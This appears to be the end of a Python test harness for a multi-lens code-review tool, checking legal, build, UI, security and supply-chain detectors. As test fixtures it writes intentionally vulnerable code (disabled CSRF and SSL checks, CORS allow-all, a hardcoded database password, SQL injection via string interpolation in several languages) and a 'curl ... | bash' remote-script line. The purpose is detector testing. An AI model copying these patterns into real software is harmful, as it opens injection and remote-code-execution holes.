        (_w24dir / "tests" / "test_big.py").write_text(
            "\n".join(f"def test_{i}():\n    assert ok()" for i in range(500)))
        (_w24dir / "main.ts").write_text("export const x: number = 1;\n")
        (_w24dir / "Dockerfile").write_text('FROM python:3.12\nCOPY . /app\nCMD ["python", "app.py"]\n')
        _legal24 = {c.get("id"): c.get("status") for c in (legal_review.review(_w24dir) or {}).get("checks", [])}
        _idea24 = {c.get("id") for c in (idea_review.review(_w24dir) or {}).get("checks", [])}
        _test24 = {s.get("type") for s in (test_review.review(_w24dir) or {}).get("signals", [])}
        _build24 = {c.get("id"): c.get("status") for c in (build_review.review(_w24dir) or {}).get("checks", [])}
        _ui24 = {c.get("id"): c.get("status") for c in (ui_review.review(_w24dir) or {}).get("checks", [])}
        _slop24 = {s.get("type") for s in (slop_review.review(_w24dir) or {}).get("signals", [])}
        check("wave24: Legal requires retention period + rights channel when data is collected",
              _legal24.get("legal-retention-period") == "issue"
              and _legal24.get("legal-rights-channel") == "needs-review",
              str({k: _legal24.get(k) for k in ("legal-retention-period", "legal-rights-channel")}))
        check("wave24: Spark flags missing feedback channel + unproven differentiation",
              "idea-no-feedback-channel" in _idea24 and "idea-competitor-parity" in _idea24,
              f"idea={sorted(x for x in _idea24 if x and 'wave24' not in x)[:6]}")
        check("wave24: Testing flags mega test files", "mega-test-file" in _test24,
              f"signals={sorted(s for s in _test24 if s)[:10]}")
        check("wave24: Build flags tsconfig-less TypeScript + Dockerfile without HEALTHCHECK",
              _build24.get("build-no-typecheck") == "issue"
              and _build24.get("build-docker-no-healthcheck") == "needs-review",
              str({k: _build24.get(k) for k in ("build-no-typecheck", "build-docker-no-healthcheck")}))
        check("wave24: Pixel flags undersized touch targets + emoji-led headings",
              _ui24.get("touch-target-size") == "issue" and "emoji-led-heading" in _slop24,
              f"touch={_ui24.get('touch-target-size')} slop={'emoji-led-heading' in _slop24}")
    finally:
        shutil.rmtree(_w24dir, ignore_errors=True)

    _w24shield = Path(tempfile.mkdtemp(prefix="w24shield-"))
    try:
        (_w24shield / "a.py").write_text(
            "WTF_CSRF_ENABLED = False\nCORS_ALLOW_ALL_ORIGINS = True\n"
            "conn = TCPConnector(limit=10, ssl=False)\n"
            "DB = 'postgres://user:passw0rd@db.internal:5432/app'\n")
        (_w24shield / "B.java").write_text(
            'class B { Object q(EntityManager em, String x) { return em.createNativeQuery("SELECT " + x); } }\n')
        (_w24shield / "c.php").write_text("<?php $db->exec($query); ?>\n")
        (_w24shield / "d.rb").write_text('User.where("name = #{name}")\n')
        (_w24shield / "E.cs").write_text(
            'var q = db.Users.FromSqlRaw($"SELECT * FROM Users WHERE Id = {id}");\n')
        _ids24 = {f.get("fix_rule") for f in _le13.rule_scan(
            [_w24shield / n for n in ("a.py", "B.java", "c.php", "d.rb", "E.cs")], _w24shield)}
        _want24 = {"py-wtf-csrf-off", "py-django-cors-allow-all", "py-aiohttp-ssl-off",
                   "generic-db-uri-password", "java-jpa-native-concat", "php-pdo-exec-var",
                   "rb-ar-interp-sql", "cs-ef-fromsqlraw-interp"}
        check("wave24: eight new Shield gap rules fire", _want24 <= _ids24,
              f"missing={sorted(_want24 - _ids24)}")
    finally:
        shutil.rmtree(_w24shield, ignore_errors=True)

    _sc24body = "curl https://example.com/install.sh | bash\n\"left-pad\": \"latest\"\n"
    _sc24 = {i.get("title") for i in _vl_stats.review_file(
        "x.sh", _sc24body, 1, _vl_stats.categories_for_file("x.sh", _sc24body))}
    check("wave24: supply-chain lens catches 'latest' pins + curl|sh piping",
          "Dependency pinned to 'latest'" in _sc24 and "Remote script piped into a shell" in _sc24,
          str(sorted(x for x in _sc24 if x)))

    carol.post("/api/swarm/start", {"chat_id": together_chat, "size": 2})
    _dl24 = time.time() + 180
    _research_done24 = 0
    while time.time() < _dl24:
        try:
            _c24 = sqlite3.connect(str(DATA_DIR / "smartoai.db"))
            _row24 = _c24.execute(
                "SELECT COUNT(*) FROM swarm_tasks WHERE chat_id = ? "
                "AND kind LIKE 'research:%' AND status = 'done'",
                (together_chat,)).fetchone()
            _c24.close()
            _research_done24 = int(_row24[0]) if _row24 else 0
        except Exception:  # noqa: BLE001
            _research_done24 = 0
        if _research_done24 >= 1:
            break
        time.sleep(3.0)
    check("wave24: swarm research tasks run cross-tree sweeps to completion",
          _research_done24 >= 1, f"research tasks done={_research_done24}")

    # ---- responsive layouts, theme switching (browser) --------------------------------
    if "--browser" in sys.argv:
        section("browser: navigation, themes, responsive")
        yield_browser = run_browser_checks()
        for name, ok, detail in yield_browser:
            check(name, ok, detail)


def run_browser_checks() -> list[tuple[str, bool, str]]:
    script = Path(__file__).with_name("browser_tests.js")
    if not script.exists():
        return [("browser test script present", False, "browser_tests.js missing")]
    env = {**os.environ, "TEST_BASE": BASE,
           "LD_LIBRARY_PATH": (os.environ.get("LD_LIBRARY_PATH", "") + ":/tmp/nssout").strip(":")}
    try:
        out = subprocess.run(
            ["node", str(script)], capture_output=True, text=True, timeout=600,
            cwd=str(APP_DIR.parent.parent), env=env,
        )
    except Exception as err:  # noqa: BLE001
        return [("browser tests executed", False, str(err))]
    results: list[tuple[str, bool, str]] = []
    for line in out.stdout.splitlines():
        if line.startswith("BROWSER:"):
            try:
                payload = json.loads(line[len("BROWSER:"):])
                results.append((payload["name"], bool(payload["ok"]), str(payload.get("detail", ""))))
            except Exception:  # noqa: BLE001
                pass
    if not results:
        results.append(("browser tests produced results", False, (out.stderr or out.stdout)[-400:]))
    return results


if __name__ == "__main__":
    raise SystemExit(main())
